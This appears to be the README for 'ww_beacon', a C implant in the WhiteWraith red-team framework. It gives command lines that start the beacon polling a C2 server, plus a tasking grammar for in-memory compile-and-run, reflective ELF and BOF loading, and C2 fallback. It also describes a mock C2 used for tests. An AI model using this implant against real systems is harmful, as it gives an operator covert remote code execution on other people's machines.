# The C beacon (`ww_beacon`)

`build/bin/ww_beacon` is WhiteWraith's implant core - the Linux/C cousin of
ShadowWraith. Operator tasking compiles in memory and runs on a resident CVM
host; ELF and BOF loading are alternative payload kinds. Everything is C:
`core/ww_beacon.c` plus `ww_crypto`, `ww_http`, `ww_slot`, `ww_loader`,
`ww_pipeline`, reusing cvm2 (no fork).

```sh
# rat_key resolved from LazyOwn's vault (AES-GCM keyring lives in LazyOwn)
bin/ww cbeacon --c2 https://127.0.0.1:4444 --client-id ww-lab-1 \
  --key ~/LazyOwn/sessions/key.aes --rat-key @~/LazyOwn/payload.json \
  [--sleep 5] [--jitter 0.2] [--once] [--xor-key HEX] [--verify-tls]

# or the raw C beacon with an already-resolved key
build/bin/ww_beacon --c2 https://127.0.0.1:4444 --client-id ww-lab-1 \
  --key ~/LazyOwn/sessions/key.aes --rat-key <unsealed>
```

- Multiple `--c2` entries: round-robin fallback on failure (T1008).
- `--rat-key` signs every request with `X-Signature: HMAC-SHA256(rat_key, body)`
  (lazyc2 validates GETs over the empty body too).
- `--key`: 32 raw bytes or 64 hex chars (lazyc2 `sessions/key.aes` format).
- `--xor-key`: optional C2-specific XOR layer on the plaintext.
- TLS via OpenSSL; certificate verification is opt-in (`--verify-tls`).

## Command grammar

| command | operation |
|---|---|
| `execute <hex-c-source>` | compile in memory, run the module once, drop it |
| `load <slot> <hex-c-source>` | compile and keep the module resident |
| `call <slot> <func> [u64...]` | re-invoke a resident module (globals persist) |
| `list` / `unload <slot>` | list / release resident modules |
| `interval <sec>` | change the poll interval |
| `id` | implant id and pid |
| `whoami` / `hostname` | current user / host name (no shell) |
| `settings [get K\|set K V]` | in-memory settings |
| `c2 list\|add <url>\|remove <url>` | mutate the C2 layer list |
| `bof <hex-elf-rel>` | load an ELF relocatable BOF in a forked child |
| `elf <hex-elf>` | reflective ELF load in a forked child |
| `cleanup` | drop modules and settings |
| `stop` | leave the loop |
| `persist` | non-goal: reports that nothing is removed |

C source is hex-encoded in the tasking line so the console needs no quoting.

## Resident host (`ww_host`)

`build/bin/ww_host` is the same slot engine behind a line protocol, useful
for manual work:

```
load <slot> <hex>
call <slot> entry [argv...]
call <slot> <func|index> [u64...]
list / drop <slot> / jit <slot> on|off / exit
```

`ww_slot_call()` calls `_start` with argv through `cvm_set_args`; direct
function calls push a frame (miniGCC functions take arguments on the guest
stack, so zero-argument functions are exact).

## BOF loader

`ww_launch --bof FILE [--bof-args "a b"] [--events F] [--dump-dir D]` and
`ww_beacon` share `core/ww_loader.c`:

- ELF64 `ET_REL`, `SHF_ALLOC` sections mapped RW into one anonymous region.
- `SHT_RELA` relocations: `R_X86_64_{64,PC32,PLT32,32,32S}` with near
  trampolines (`movabs rax, target; jmp rax`) when the target is more than
  2 GiB away.
- Externals resolved against a small BOF API: `ww_print`, `ww_read`,
  `ww_exit`, `ww_now_ns`.
- Entry symbol: `ww_bof_main`, else `go`, else `main`.
- BOFs must be built PIC (`-fPIC -nostdlib`); absolute 32-bit relocs to high
  addresses fail loudly.
- Executable sections are page-isolated from data sections during layout, so
  `.data` stays writable after the RX flip; the trampoline pool clobbers
  `%rax` (caller-saved at call sites).

## Test C2

`build/bin/ww_mock_c2 <port> <keyfile> [rat_key] [command]` serves one queued
command over lazyc2's envelope and prints decrypted reports. `tests/test_c_beacon.py`
uses it for the `id`, `execute` and resident-module checks.
